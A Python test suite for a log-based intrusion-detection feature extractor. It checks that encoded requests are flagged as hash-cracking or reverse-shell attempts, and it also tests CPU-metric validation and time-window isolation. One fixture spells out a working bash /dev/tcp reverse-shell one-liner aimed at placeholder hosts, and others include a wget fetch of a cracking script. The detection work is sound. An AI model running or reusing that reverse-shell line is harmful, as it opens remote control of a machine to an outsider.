"""Semantic, missingness, temporal and isolation checks for the frozen follow-up."""
import base64
import json
import sys
from pathlib import Path
from urllib.parse import quote
import numpy as np
from triage.targeted_behavior import extract,target_features,FIELDS
from triage.rich_features import DetectorVocabulary

sys.path.insert(0,str(Path(__file__).resolve().parents[1]/'scripts'))
from run_mlp_targeted_behavior import width


def request(command, field='x', path='/arbitrary.php'):
    value=quote(base64.b64encode(json.dumps(command).encode()).decode(),safe='')
    return {'LogData':{'RawLogData':[f'10.0.0.1 - - [time] "GET {path}?{field}={value} HTTP/1.1" 200 10 "-" "browser"']}}


def test_request_intent_is_semantic_and_entity_invariant():
    a,_=extract(request(['/tmp/a/wphashcrack.sh','-u','alice','-w','/a']), 'aminer')
    b,_=extract(request(['/other/wphashcrack.sh','-u','bob','-w','/b'],'renamed','/different'), 'aminer')
    assert a==b and a['hash_crack_request']==1 and a['shell_tcp_request']==0
    c,_=extract(request(['wget','https://example.com/wphashcrack.sh']), 'aminer')
    assert c['decoded_request_seen']==1 and c['hash_crack_request']==0
    assert all('execution' not in k for k in a)


def test_reverse_intent_requires_shell_and_redirections():
    for host,fd in [('10.0.0.1',196),('192.0.2.2',45)]:
        v,_=extract(request(['bash','-c',f"'0<&{fd};exec {fd}<>/dev/tcp/{host}/1234; sh <&{fd} >&{fd} 2>&{fd}'",'&']),'aminer')
        assert v['shell_tcp_request']==1
    v,_=extract(request(['echo','/dev/tcp/10.0.0.1/1234']),'aminer')
    assert v['shell_tcp_request']==0


def test_reject_invalid_payload_non_command_and_ambiguous_logs():
    for cmd in ({'command':'john'},[],['john',1], 'john'):
        v,_=extract(request(cmd),'aminer');assert v['decoded_request_seen']==0
    raw=request(['john']);raw['LogData']['RawLogData']*=2
    v,a=extract(raw,'aminer');assert not any(v.values()) and a['ambiguous_logs']
    v,_=extract({'full_log':'"GET /?x=invalid%% HTTP/1.1"'},'wazuh')
    assert not any(v.values())


def test_cpu_missing_zero_out_of_range_and_no_aggregate_substitution():
    def cpu(total,user):return {'LogData':{'RawLogData':[json.dumps({'system':{'cpu':{'total':{'norm':{'pct':total}},'user':{'norm':{'pct':user}}}}})]}}
    v,_=extract(cpu(0,0),'aminer');assert v['cpu_seen']==1 and v['cpu_total_max']==0
    for total in (None,float('nan'),float('inf'),True,-0.1,1.1):
        v,a=extract(cpu(total,0),'aminer');assert v['cpu_seen']==0 and a['invalid_cpu']
    v,_=extract({'AnalysisComponent':{'AnomalyScores':[{'Avg':0.99}]}},'aminer')
    assert not any(v.values())


def test_exact_temporal_boundaries_scenario_isolation_and_no_label_reset():
    seconds={('a',10):{'cpu_seen':1,'cpu_total_max':0.4},('a',20):{'cpu_seen':1,'cpu_total_max':0.2}}
    expected=target_features(seconds,'a',20)
    assert expected[4]==0.2 and expected[10]==0.4
    for key in [('a',9),('a',21),('b',19)]:seconds[key]={'cpu_total_max':1.0}
    seconds['a',10]['label']='unknown';seconds['a',20]['label']='new_phase'
    assert target_features(seconds,'a',20)==expected
    assert target_features({},'a',20)==[0.0]*12
    seconds['a',19]={'cpu_total_max':0.6}
    assert target_features(seconds,'a',20)[10]==0.6


def test_vocabulary_unseen_heldout_and_arithmetic_capacity():
    training=[{'aminer:type=TrainDetector':1}]*2
    v=DetectorVocabulary().fit(training)
    x,a=v.transform([{'aminer:type=TestDetector':100}])
    assert 'aminer:type=TestDetector' not in v.names and a['unseen_alerts']==100
    for d in (146,148):
        h=width(d);assert h==60
        baseline=(d+33)*64+362;candidate=(d+45)*h+362
        assert abs(candidate-baseline)<=4
